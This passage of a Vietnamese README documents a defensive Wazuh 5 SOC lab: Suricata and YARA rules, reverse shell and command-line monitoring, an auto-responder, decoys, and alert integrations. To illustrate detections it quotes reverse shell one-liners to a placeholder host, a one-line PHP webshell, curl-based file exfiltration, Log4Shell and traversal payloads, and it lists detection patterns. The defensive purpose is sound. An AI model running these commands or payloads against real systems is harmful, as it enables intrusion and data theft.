- Rule cục bộ `suricata/rules/local.rules` (sid 9000001+): Nmap SYN scan, port scan, Nikto/sqlmap/NSE UA, SQLi, path
  traversal, webshell, EICAR qua HTTP, SSH connection burst.
- Rule rò rỉ dữ liệu (egress, sid 9000031+): nội dung `/etc/passwd` hoặc `/etc/shadow` gửi ra qua HTTP, nghi đào hầm
  DNS (nhãn truy vấn quá dài), và kết nối ra các cổng C2 nghi ngờ (4444, 1337, 9001…). Các rule này canh `$HOME_NET -> any`
  nên nổ khi dữ liệu rời khỏi endpoint (MITRE T1048 / T1041).
- Rule tấn công web tầng ứng dụng (sid 9000035+): command injection (ký tự shell `;` `|` `` ` `` hoặc `$()` theo sau là
  lệnh trong URI — rule cũ chỉ bắt tên tham số kiểu `cmd=`), LFI / PHP wrapper (`php://`, `data://`, `phar://`…), tra cứu
  Log4Shell `${jndi:…}` trong header, và path traversal mã hoá kép / overlong (`%252e%252e`, `%c0%ae`) né được rule
  traversal giải mã một lớp (MITRE T1190, T1059).
- `SURICATA_UPDATE=yes` để tải thêm bộ ET Open bằng `suricata-update` (cần Internet).
- `eve.json` chỉ giữ `alert, http, ssh, fileinfo, anomaly, drop` để không làm ngập Wazuh; Wazuh decode bằng integration
  `suricata` chuẩn.

### 6.4 YARA

`yara-watch.sh` dùng `inotifywait` theo dõi `/var/www/html/uploads`, `/tmp`, `/home`. File mới khớp rule trong
`yara/rules.yar` (EICAR, webshell PHP, reverse shell) được ghi một dòng JSON vào `/var/log/yara/yara.json` và
**chuyển vào `/var/quarantine`** (tắt bằng `YARA_QUARANTINE=false`). Thêm rule: sửa `yara/rules.yar` rồi
`docker compose restart debian13`.

Ngoài rule chữ nguyên văn `PHP_Webshell_Generic`, còn có `PHP_Webshell_Obfuscated` bắt các webshell **ngụy trang** mà rule
chữ bỏ sót: tên hàm dựng bằng cách nối `chr()`, gọi hàm qua biến với dữ liệu HTTP (`$f($_GET[...])`), `call_user_func` trên
dữ liệu HTTP, `preg_replace` cờ `/e`, giải mã lồng rồi thực thi, và biến-biến. Tên rule có chữ `Webshell` nên khi khớp vẫn sinh
finding **critical** *YARA – webshell PHP trên web server*. (Vá lỗ hổng: kẻ tấn công chỉ cần làm rối payload là lách được rule
chữ, trước đây chỉ sinh cảnh báo FIM mức thấp.)

Cả hai rule webshell đều nhận diện cả `<?php` **lẫn** `<?=` (thẻ echo ngắn luôn bật), nên `<?= system($_GET[0]) ?>` bị bắt
như webshell `<?php` thường; template bình thường như `<?= $title ?>` thì không khớp vì phải có thêm mẫu thực thi lệnh.

### 6.5 Fail2Ban và UFW

- Jail: `sshd`, `apache-auth`, `apache-badbots`, `apache-noscript`; `maxretry=5`, `bantime=10m`, backend `polling`.
- Khi ban: chặn bằng iptables **và** ghi JSON qua action `wazuh-json` → rule *Fail2Ban – IP bị chặn do brute force*.
  (Wazuh 5 cũng có rule chuẩn *Fail2Ban banned an address* đọc từ `fail2ban.log`.)
- Gỡ chặn: `docker compose exec debian13 fail2ban-client unban --all`.
- UFW bật lúc khởi động (cần `NET_ADMIN`, đã cấp). Tắt bằng `ENABLE_UFW=false`.

### 6.6 Phát hiện reverse shell (fileless)

YARA và FIM dựa trên file, nên reverse shell chạy hẳn trong bộ nhớ (vd `bash -i >& /dev/tcp/host/port 0>&1`
hay `nc host port -e /bin/sh`) không để lại gì trên đĩa và lọt qua. `revshell-watch.sh` quét `/proc` mỗi
`REVSHELL_INTERVAL` giây (mặc định 10) tìm tiến trình thông dịch (`bash`, `sh`, `python`, `nc`, `socat`…) có
stdin/stdout/stderr là **socket** đang kết nối ra ngoài — dấu hiệu reverse shell — rồi ghi một dòng JSON vào
`/var/log/revshell/revshell.json`. Wazuh agent đọc nó; rule *Reverse shell – tiến trình kết nối ngược ra ngoài*
sinh finding mức `critical` (MITRE T1059) kèm tiến trình và IP/cổng đích.

> Trong Docker, `auditd` không giám sát được `execve` (không có hệ thống audit của nhân, thiếu `CAP_AUDIT_CONTROL`),
> nên watcher `/proc` này là cách phù hợp cho container. Trên server Ubuntu thật, dùng bộ luật auditd của chế độ
> server (`agent/ubuntu/files/auditd-mini-soc.rules.tpl`, xem `docs/production.vi.md`) để giám sát ở mức execve.

### 6.7 Giám sát dòng lệnh (execmon)

Nhiều bước sau khi xâm nhập không để lại file hay dấu vết mạng: đọc `/etc/shadow`, chạy payload `base64 -d`, dừng
Fail2Ban, `ufw disable`, xoá log hay lịch sử lệnh, đặt bit SUID, `grep -r password`, gửi file ra ngoài bằng
`curl --data-binary @…`, mã hoá file bằng `openssl enc`. Vì vậy `debian13` ghi lại **mọi lệnh được thực thi**:
[snoopy](https://github.com/a2o/snoopy) được nạp qua `/etc/ld.so.preload`, ghi mỗi `execve` vào syslog, rsyslog ghi ra
`/var/log/snoopy.log` (`/etc/rsyslog.d/30-snoopy.conf`), rồi `execmon.py` đổi từng dòng thành JSON trong
`/var/log/execmon/exec.json` (bỏ qua lệnh của healthcheck Docker và của Wazuh agent). Decoder tuỳ chỉnh đưa vào các trường
`process.command_line`, `process.executable`, `user.name`, và 13 rule Sigma tên *Lệnh - …* sinh finding với đúng mã
ATT&CK (T1059.004, T1140, T1003.008, T1070.002, T1070.003, T1562.001, T1562.004, T1548.001, T1136.001, T1552.001,
T1048.003, T1486, T1105).

Đo bằng `benchmark/` (bộ chính, cùng với FIM tức thời `/etc`): bắt 26/28 kỹ thuật thay vì 17, không thêm báo nhầm khi chỉ
có hoạt động bình thường, RAM không đổi; số sự kiện vào indexer mỗi lượt tăng khoảng 2,5 lần. Giới hạn, cũng đã đo
(`benchmark/holdout/`): rule so khớp dòng lệnh nên lệnh có sẵn của shell và chuyển hướng (`: > /var/log/auth.log`,
`unset HISTFILE`), lệnh Python một dòng và chương trình biên dịch tĩnh đều không thấy, và ai có root đều xoá được
`/etc/ld.so.preload`.

> snoopy hợp cho lab chạy trong container. Trên server thật nên dùng auditd ghi `execve` ở mức kernel (chế độ production
> có sẵn `agent/ubuntu/files/auditd-mini-soc.rules.tpl`), thứ mà một thư viện nạp ở user-space không che được.

### 6.8 Phản ứng tự động có giới hạn (mini-soc-responder)

`agent/ubuntu/files/mini-soc-responder.py` chạy ngay trên máy được giám sát (lab: `debian13`; server thật: cài bằng
`install-agent.sh --response`). Nó đọc các tín hiệu tin cậy cao **ghi trên chính máy đó** rồi hành động trong vài giây,
không cần chờ manager:

| Tín hiệu | Nguồn | Hành động |
|---|---|---|
| Reverse shell (shell/netcat/python có socket ra ngoài) | `revshell-watch.sh` (lab), auditd `key=shell_net` (server có `--auditd`) | **Chặn IP** đích (vào + ra) và **khoá phiên** user chạy nó (giết tiến trình, cho tài khoản hết hạn: chặn cả đăng nhập bằng khoá SSH) |
| Webshell / mã độc | YARA watcher | Ghi nhận để tương quan |
| File mồi / tài khoản mồi (mục 6.9) | `mini-soc-decoy`, auditd `key=decoy` | Thử tài khoản mồi: **chặn IP** nguồn. Đọc file mồi: **khoá phiên** user nếu auditd biết chắc ai đọc |
| ≥ 2 loại tín hiệu nghiêm trọng khác nhau trong 10 phút | | **Cô lập máy**: chỉ giữ localhost, manager Wazuh và IP quản trị |

Luôn có rào chắn:

- **Danh sách loại trừ**: IP trong `/etc/mini-soc/admin-ips` (install-agent.sh tự thêm IP phiên SSH lúc cài và mọi
  `--admin-ip`), `EXCLUDE_IPS`, IP manager, localhost, IP của chính máy; user `root`, tài khoản hệ thống và quản trị viên
  (nhóm `sudo`/`admin`/`wheel`, trừ khi `LOCK_ADMINS=yes`) không bao giờ bị khoá.
- **Tự hoàn tác** sau TTL (mặc định chặn 15 phút, khoá 15 phút, cô lập 10 phút), kể cả khi responder khởi động lại;
  `systemctl stop mini-soc-responder` hoặc `mini-soc-responder --revert-all` gỡ ngay mọi thứ.
- **Giới hạn số lần**: tối đa `MAX_ACTIONS_PER_HOUR` (10) hành động/giờ, cô lập tối đa `MAX_ISOLATE_PER_DAY` (1) lần/ngày.
- **Ghi lại mọi quyết định** (đã làm, chỉ quan sát, bỏ qua và lý do, hoàn tác, lỗi) vào `/var/log/mini-soc/response.json`;
  Wazuh biến chúng thành finding *Phản ứng tự động - …* (cô lập: critical; chặn / khoá: high), nên Telegram/email cũng nhận được.
- **Chế độ**: `off` | `observe` (chỉ ghi điều sẽ làm) | `enforce`. Lab mặc định `observe` (`LAB_RESPONSE_MODE` trong
  `.env`) để các kịch bản tấn công sau không bị chặn giữa chừng; server thật mặc định `off`.

```bash
docker compose exec debian13 python3 /usr/local/sbin/mini-soc-responder --status       # đang chặn/khoá gì
docker compose exec debian13 python3 /usr/local/sbin/mini-soc-responder --revert-all   # gỡ hết ngay
# thử một hành động (vẫn qua loại trừ + giới hạn):
docker compose exec -e MINISOC_MODE=enforce debian13 python3 /usr/local/sbin/mini-soc-responder --test block_ip 172.30.30.100 --ttl 60
```

`tests/run-e2e.sh` có một bước riêng: bật `enforce` với TTL 45 giây, chạy reverse shell, kiểm tra IP attacker bị chặn và
victim bị khoá, IP manager được loại trừ, mọi thứ tự gỡ sau TTL, cô lập cắt attacker nhưng giữ đường tới manager, rồi
trả responder về chế độ cũ.

> Giới hạn: tín hiệu là những gì máy đó tự thấy; reverse shell qua cổng của dịch vụ hợp lệ hay qua máy trung gian trong
> danh sách loại trừ thì không bị chặn. Chặn IP không hiệu quả với kẻ tấn công đổi IP liên tục. Khoá phiên dựa vào PAM
> (`usermod --expiredate`), nên dịch vụ không qua PAM vẫn có thể cho đăng nhập.

### 6.9 File mồi và tài khoản mồi (mini-soc-decoy)

`agent/ubuntu/files/mini-soc-decoy.py` đặt vài thứ **không ai hợp lệ cần đụng tới** rồi theo dõi chúng. Vì vậy mỗi lần
đụng tới là một cảnh báo ít báo nhầm, và không phụ thuộc kẻ tấn công gõ lệnh gì (`cat`, `grep -r`, `tar`, script Python,
tải qua web… đều chạm vào cùng một file):

| Mồi | Mặc định | Báo gì |
|---|---|---|
| File mồi | `/root/.aws/credentials`, `<web root>/.env.backup`, `/var/backups/db-root.cnf` (khoá AWS / mật khẩu DB giả, có mã đánh dấu riêng) | *Mồi - file mồi bị mở hoặc đọc* (high) |
| Tài khoản mồi | `svc-deploy`, `backup-adm`: đã hết hạn, khoá mật khẩu, shell `nologin`, nên **không thể đăng nhập thật** | *Mồi - đăng nhập bằng tài khoản mồi* (critical) |

Nội dung file mồi trỏ tới tài khoản mồi: kẻ tấn công lấy "mật khẩu tìm được" đi đăng nhập là lộ diện, kèm IP nguồn.
Script không bao giờ ghi đè file có sẵn; `--remove` gỡ đúng những gì nó đã tạo.

- **Theo dõi**: inotify trên file mồi, đọc `auth.log` cho tài khoản mồi, access log của Apache/nginx cho file mồi trong web
  root (lấy IP người tải). Không có auditd thì user đã đọc file chỉ là **đoán** (tiến trình còn giữ file, hoặc lệnh vừa
  chạy có nhắc tới file); đoán không ra thì để trống. Server có `--auditd`: luật `-w <file mồi> -p rwa -k decoy` ghi chính
  xác user (auid) và chương trình, thêm finding *auditd - file mồi bị đụng tới*.
- **Phản ứng** (khi responder ở `enforce`): thử tài khoản mồi thì **chặn IP nguồn**; đọc file mồi thì **khoá phiên** user,
  nhưng chỉ khi auditd cho biết chắc ai đọc. Tải file mồi qua web thì **không tự chặn IP** (sau reverse proxy / CDN, IP đó
  có thể là proxy). Mọi tín hiệu mồi vẫn được tính vào tương quan để cô lập máy.
- **Lab**: `debian13` tự tạo mồi lúc khởi động (`LAB_DECOYS=yes` trong `.env`); FIM được cấu hình bỏ qua file mồi.

```bash
docker compose exec debian13 python3 /usr/local/sbin/mini-soc-decoy --list
docker compose exec debian13 tail -f /var/log/mini-soc/decoy.json
```

Đo bằng benchmark (`benchmark/reference/decoy-*.json`), bộ né `holdout/` gồm 3 cách lục mật khẩu mà rule dựa trên dòng lệnh khó bắt:

| Kỹ thuật né | Mồi TẮT | Mồi BẬT |
|---|---|---|
| Script Python lục mật khẩu (dòng lệnh không có từ khoá nào) | không bắt | **bắt (high)** |
| `find -exec cat` gom file cấu hình | bắt | bắt |
| SSH bằng tài khoản dịch vụ tìm được trong file | không bắt | **bắt (critical)** |
| **Tổng** | **1/3** | **3/3** |

Mồi bắt đúng 2 trường hợp mà giám sát dòng lệnh bỏ sót, vì chạm vào mồi mới là tín hiệu, không phải câu lệnh.

`tests/run-e2e.sh` có bước riêng: user victim `grep -ri password /var/backups`, attacker tải `/.env.backup` qua web rồi
thử SSH bằng `svc-deploy`. Kiểm tra: ghi đúng user victim, đúng IP attacker, responder đề xuất chặn IP attacker, và có
finding cho cả file mồi lẫn tài khoản mồi.

> Báo nhầm đã biết: **sao lưu cả thư mục** chứa file mồi (VD `tar` cả web root, rsync `/root`) cũng đọc file mồi. Trên
> server có job sao lưu, loại file mồi khỏi bản sao lưu (`tar --exclude=.env.backup`) hoặc dời mồi ra chỗ khác bằng
> `DECOY_FILES` trong `/etc/mini-soc/decoy.conf`. Lệnh chỉ liệt kê (`ls`, `find -name`) không mở file nên không báo.
> Kẻ tấn công đã biết có mồi thì có thể né; mồi là một lớp phát hiện thêm, không thay cho các lớp khác.

---

## 7. Tích hợp: VirusTotal, OTX, LLM, Telegram/email, Shuffle → Jira

`soc-enricher` (`integrations/soc-enricher/enricher.py`, chỉ dùng thư viện chuẩn Python) đọc finding mới từ
`wazuh-findings-v5-*` có mức ≥ `MIN_LEVEL`, gộp trùng trong `DEDUP_WINDOW_MINUTES`, rồi:

| Bước | Bật khi có | Làm gì |
|---|---|---|
| AlienVault OTX | `OTX_API_KEY` | Tra uy tín `source.ip` (bỏ qua IP nội bộ, trừ khi `OTX_CHECK_PRIVATE_IPS=true`) |
| VirusTotal | `VIRUSTOTAL_API_KEY` | Tra `file.hash.sha256` (finding YARA/FIM), tự giới hạn 4 request/phút, có cache |
| LLM | `LLM_PROVIDER` + `LLM_API_KEY` + `LLM_MODEL` | Tóm tắt cảnh báo: chuyện gì xảy ra, mức độ, 2 bước xử lý đầu tiên (tiếng Việt) |
| Lưu kết quả | luôn bật | Index `soc-enriched-alerts` trên wazuh-indexer (xem bằng Discover) |
| Shuffle | `SHUFFLE_WEBHOOK_URL` | POST JSON cảnh báo vào webhook của workflow |
| Jira trực tiếp | `JIRA_DIRECT=true` + `JIRA_*` | Tạo issue qua REST API v3 (Basic auth: email + API token) |

Không có key nào thì service vẫn chạy và chỉ ghi `soc-enriched-alerts`. Đặt key trong `.env` rồi
`docker compose up -d soc-enricher`.

**LLM:** `LLM_PROVIDER=openai` dùng cho mọi API tương thích OpenAI (OpenAI, OpenRouter, vLLM, LM Studio, **Ollama**:
`LLM_BASE_URL=http://<ollama-host>:11434/v1`, `LLM_API_KEY=ollama`). `LLM_PROVIDER=anthropic` gọi Messages API.
Đặt `LLM_MODEL` theo tên model của nhà cung cấp bạn dùng.

### Thông báo cảnh báo nghiêm trọng qua Telegram / email

Mặc định **tắt**. Khi điền token Telegram và/hoặc máy chủ SMTP trong `.env`, `soc-enricher` gửi một tin ngắn cho
mỗi finding từ mức `NOTIFY_MIN_LEVEL` trở lên (mặc định `critical`): tên cảnh báo, máy, IP nguồn/đích, file,
mã MITRE, thời điểm, số engine VirusTotal báo độc và tóm tắt LLM nếu có.

```bash
# .env
TELEGRAM_BOT_TOKEN=123456:ABC...      # tạo bot với @BotFather
TELEGRAM_CHAT_ID=-1001234567890       # chat của bạn hoặc nhóm trực (nhóm thường là số âm)
SMTP_HOST=smtp.example.com            # email: tuỳ chọn, dùng cùng lúc với Telegram được
SMTP_USER=soc@example.com
SMTP_PASSWORD=...                     # với Gmail/Microsoft 365 dùng app password
EMAIL_TO=oncall@example.com,lead@example.com

docker compose up -d soc-enricher                                     # production: thêm --profile enrich
docker compose exec soc-enricher python3 /app/enricher.py --test-notify   # gửi 1 tin thử
```

| Biến | Mặc định | Ý nghĩa |
|---|---|---|
| `NOTIFY_MIN_LEVEL` | `critical` | Mức thấp nhất được gửi. Đặt `high` nếu muốn nhận nhiều hơn |
| `NOTIFY_MAX_PER_HOUR` | `20` | Tối đa số tin mỗi giờ; vượt thì gom lại thành **một tin tổng hợp** khi có chỗ, để một đợt tấn công ồn ào không làm ngập điện thoại |
| `SMTP_SECURITY` | `starttls` | `starttls` (587), `ssl` (465), `none` (chỉ trong mạng nội bộ) |
| `DASHBOARD_URL` | trống | Đường dẫn dashboard đính kèm trong tin |
| `TELEGRAM_API_URL` | `https://api.telegram.org` | Chỉ đổi khi kiểm thử với dịch vụ giả lập |

Cùng một cảnh báo (cùng rule, máy, IP, file) chỉ gửi một lần trong `DEDUP_WINDOW_MINUTES`. Tin gửi qua Telegram/email
đi ra ngoài mạng của bạn: nội dung có tên máy, IP, đường dẫn file. Đã kiểm thử bằng Telegram Bot API và máy chủ SMTP
giả lập (`python3 tests/test-notify.py`, và `tests/run-e2e.sh` khi chạy kèm `tests/docker-compose.mock.yml`); chưa thử với
bot Telegram và hộp thư thật.

### Shuffle → Jira Service Management

1. Bật Shuffle (mục 4), mở `http://<host>:3001`, tạo tài khoản admin.
2. **Workflows → New workflow** `Wazuh → Jira`. Thêm trigger **Webhook**, bấm *Start*, copy URL webhook.
   Trong `.env`, đặt `SHUFFLE_WEBHOOK_URL` = URL đó nhưng thay host bằng `http://shuffle-backend:5001`
   (soc-enricher gọi từ trong mạng Docker), rồi `docker compose up -d soc-enricher`.
3. Thêm app **Jira** (Shuffle tự tải app từ Docker Hub/GitHub lần đầu, cần Internet). Authentication:
   `url` = `https://<site>.atlassian.net`, `username` = email Atlassian, `password` = API token
   (tạo ở id.atlassian.com → Security → API tokens).
4. Action **Create issue**: project key (vd. `SOC`), issue type, summary = `$exec.rule`,
   description = `$exec.description`, labels = `$exec.level`.
5. Chạy `docker compose exec attacker bash /opt/attacks/03-malware-drop.sh` và xem tab *Executions* của workflow.

Payload gửi vào webhook (rút gọn):

```json
{
  "rule": "YARA - webshell PHP trên web server", "level": "critical",
  "mitre": {"tactic": ["Persistence"], "technique": ["T1505"]},
  "agent": "debian13", "source_ip": null,
  "file": {"path": "/var/www/html/uploads/shell.php", "sha256": "ac5b09..."},
  "threat_intel": {"virustotal": {"malicious": 61, "link": "https://www.virustotal.com/gui/file/ac5b09..."}},
  "llm_summary": "- ...", "description": "Rule: ...\nAgent: ...\n..."
}
```

---

## 8. Kết nối Windows 11 + Sysmon

Windows 11 không chạy được trong Docker trên host Linux, nên dùng **VM** (KVM/VirtualBox/Hyper-V) hoặc máy thật cùng mạng
với máy chạy Docker.

1. Trước khi chạy `setup.sh`, đặt `WAZUH_MANAGER_PUBLIC_ADDRESS=<IP máy chạy Docker>` trong `.env` để IP này nằm trong
   chứng chỉ của manager (đã chạy rồi thì xoá `config/` và chạy lại `setup.sh` + `docker compose up -d --force-recreate`).
2. Cho VM thấy cổng của manager: đặt `AGENT_BIND_ADDRESS` và `API_BIND_ADDRESS` (và `LAB_BIND_ADDRESS` nếu chạy
   `simulate-attacks.ps1`) trong `.env` bằng IP của host trong mạng của VM, vd `192.168.122.1` với mạng mặc định của
   KVM/libvirt, rồi `docker compose up -d`. Mở cổng 1517 và 55000 trên firewall của host cho VM Windows.
3. Tạo token: `./scripts/mint-token.sh <IP máy chạy Docker>`
4. Trên Windows (PowerShell Administrator), copy thư mục `endpoints/windows11/` sang rồi chạy:

   ```powershell
   Set-ExecutionPolicy -Scope Process Bypass
   .\install-agent.ps1 -EnrollmentToken "<token>" -AgentMsi "C:\Users\you\Downloads\wazuh-agent-5.0.0-1.msi"
   ```

   Script cài Sysmon (cấu hình SwiftOnSecurity), cài agent với `WAZUH_ENROLLMENT_TOKEN`, thêm kênh
   `Microsoft-Windows-Sysmon/Operational` và `Microsoft-Windows-PowerShell/Operational`. File MSI lấy từ trang tải
   của Wazuh hoặc mục **Deploy new agent** trên dashboard.
5. Sinh sự kiện thử (an toàn): `.\simulate-attacks.ps1 -LabUrl http://<IP máy chạy Docker>:8080/`
   (recon tài khoản, PowerShell `-EncodedCommand`, `certutil` tải file, scheduled task). Integration `windows-sysmon`,
   `windows-powershell`, `windows-security` của Wazuh 5 đã bật sẵn.

---

## 9. Biến môi trường

Xem đầy đủ trong `.env.example`. Hay dùng:

| Biến | Mặc định | Ý nghĩa |
|---|---|---|
| `WAZUH_VERSION` | `5.0.0` | Tag image Wazuh |
| `INDEXER_HEAP_SIZE` | `2g` | Heap của wazuh-indexer. Không đặt dưới `2g` (xem mục 11) |
| `SOC_NET_PREFIX` / `SOC_AGENT_NET_PREFIX` / `SOC_LAB_NET_PREFIX` | `172.30.10` / `172.30.20` / `172.30.30` | Dải mạng Docker: backend / agent / lab |
| `SURICATA_IFACE` | *(mọi card)* | Ép Suricata nghe một card thay vì tất cả |
| `WAZUH_MANAGER_PUBLIC_ADDRESS` | tự phát hiện | IP/DNS mà agent ngoài Docker dùng để gọi manager |
| `DASHBOARD_PORT` / `TARGET_HTTP_PORT` / `TARGET_SSH_PORT` | `443` / `8080` / `2222` | Cổng publish |
| `LAB_BIND_ADDRESS` / `AGENT_BIND_ADDRESS` / `API_BIND_ADDRESS` | `127.0.0.1` | Địa chỉ nghe của cổng dashboard + debian13 / agent 1514-1517 / API 55000. Không đặt `0.0.0.0` trên máy có IP công khai |
| `VICTIM_PASSWORD` | *(setup.sh sinh ngẫu nhiên)* | Mật khẩu SSH của tài khoản `victim` trên debian13, dùng cho kịch bản tấn công |
| `TARGET_BASE_IMAGE` | `debian:13` | Ảnh nền máy nạn nhân |
| `ENABLE_UFW`, `YARA_QUARANTINE` | `true` | Bật UFW / cách ly file YARA |
| `SURICATA_UPDATE` | `no` | Tải bộ rule ET Open lúc khởi động |
| `ENABLE_STANDARD_INTEGRATIONS` | `suricata,iptables` | Integration chuẩn của Wazuh 5 cần bật |
| `MIN_LEVEL` | `high` | Mức finding tối thiểu soc-enricher xử lý |
| `VIRUSTOTAL_API_KEY`, `OTX_API_KEY` | trống | Bật tra cứu threat intel |
| `LLM_PROVIDER`, `LLM_API_KEY`, `LLM_BASE_URL`, `LLM_MODEL` | trống | Bật tóm tắt bằng LLM |
| `SHUFFLE_WEBHOOK_URL` | trống | Gửi cảnh báo sang Shuffle |
| `JIRA_DIRECT`, `JIRA_URL`, `JIRA_EMAIL`, `JIRA_API_TOKEN`, `JIRA_PROJECT_KEY` | `false` / trống | Tạo ticket Jira trực tiếp |
| `TELEGRAM_BOT_TOKEN`, `TELEGRAM_CHAT_ID`, `SMTP_*`, `EMAIL_TO`, `NOTIFY_MIN_LEVEL` | trống / `critical` | Gửi cảnh báo nghiêm trọng qua Telegram / email (mục 7) |

---

## 10. Vận hành hằng ngày

```bash
docker compose ps                          # trạng thái
docker compose logs -f wazuh.manager       # log manager
docker compose logs -f soc-enricher        # cảnh báo đã làm giàu / chuyển tiếp
docker compose exec debian13 tail -f /var/log/suricata/fast.log
docker compose exec debian13 fail2ban-client status sshd
docker compose stop                        # dừng, giữ dữ liệu
docker compose down                        # xoá container, giữ volume
docker compose down -v && rm -rf config/   # xoá sạch (dữ liệu + chứng chỉ + mật khẩu)
```

- **Đổi mật khẩu** sau lần khởi động đầu: dùng `password-tool.sh` trong container indexer theo tài liệu Wazuh 5
  (sửa file trong `config/credentials/` sau khi đã chạy không có tác dụng).
- **Truy vấn finding nhanh** (không cần dashboard):
  ```bash
  PASS=$(grep ADMIN config/credentials/indexer.env | cut -d= -f2-)
  docker compose exec wazuh.indexer curl -sk -u "admin:$PASS" -H 'Content-Type: application/json' \
    "https://localhost:9200/wazuh-findings-v5-*/_search?size=0" \
    -d '{"aggs":{"r":{"terms":{"field":"wazuh.rule.title","size":20}}}}'
  ```

---

## 11. Xử lý sự cố

| Triệu chứng | Cách xử lý |
|---|---|
| `wazuh.indexer` restart liên tục, log `max virtual memory areas vm.max_map_count` | `sudo sysctl -w vm.max_map_count=262144` |
| Log `max file descriptors [...] too low` | Docker daemon bị giới hạn `nofile`; tăng `LimitNOFILE` của dịch vụ docker (systemd) |
| `bind source path does not exist: ./config/...` | Chưa chạy `./scripts/setup.sh` |
| `Pool overlaps with other one on this address space` | một dải mạng của lab trùng mạng khác → đổi `SOC_NET_PREFIX`, `SOC_AGENT_NET_PREFIX` hoặc `SOC_LAB_NET_PREFIX` |
| `content-init` thoát với lỗi | `docker compose logs content-init`; chạy lại `docker compose up content-init` (idempotent) |
| Không thấy cảnh báo Suricata | Kiểm tra `docker compose logs content-init` có dòng *integration 'suricata' đã bật và Engine decode được* |
| Agent Windows lỗi `no alternative certificate subject name matches target` | IP host chưa có trong chứng chỉ → mục 8 bước 1 |
| Log manager có `circuit_breaking_exception: [parent] Data too large`, sự kiện/finding bị thiếu | Heap indexer quá nhỏ: đặt `INDEXER_HEAP_SIZE=2g` trở lên rồi `docker compose up -d wazuh.indexer` |
| Cảnh báo xuất hiện chậm | Bình thường: detector của Wazuh 5 chạy 1–2 phút/lần |
| Attacker bị chặn, không chạy tiếp kịch bản | `docker compose exec debian13 fail2ban-client unban --all` |

---

## 12. Tài liệu tham khảo

[Wazuh Docker deployment](https://documentation.wazuh.com/current/docker/wazuh-container.html) ·
[Wazuh 5.0.0 release notes](https://documentation.wazuh.com/current/release-notes/release-5-0-0.html) ·
[wazuh-docker](https://github.com/wazuh/wazuh-docker) ·
[Wazuh indexer Content Manager API](https://github.com/wazuh/wazuh-indexer-plugins/tree/main/docs/ref/modules/content-manager) ·
[Suricata IPS/inline](https://docs.suricata.io/en/latest/setting-up-ipsinline-for-linux.html) ·
[YARA](https://virustotal.github.io/yara/) ·
[Fail2Ban](https://github.com/fail2ban/fail2ban) ·
[Shuffle install guide](https://github.com/frikky/shuffle/blob/master/.github/install-guide.md) ·
[VirusTotal Public vs Premium API](https://docs.virustotal.com/reference/public-vs-premium-api) ·
[AlienVault OTX API](https://otx.alienvault.com/api) ·
[Jira Cloud REST API – create issue](https://developer.atlassian.com/cloud/jira/platform/rest/v3/api-group-issues/#api-rest-api-3-issue-post) ·
[Sysmon](https://learn.microsoft.com/sysinternals/downloads/sysmon) ·
[SwiftOnSecurity sysmon-config](https://github.com/SwiftOnSecurity/sysmon-config)
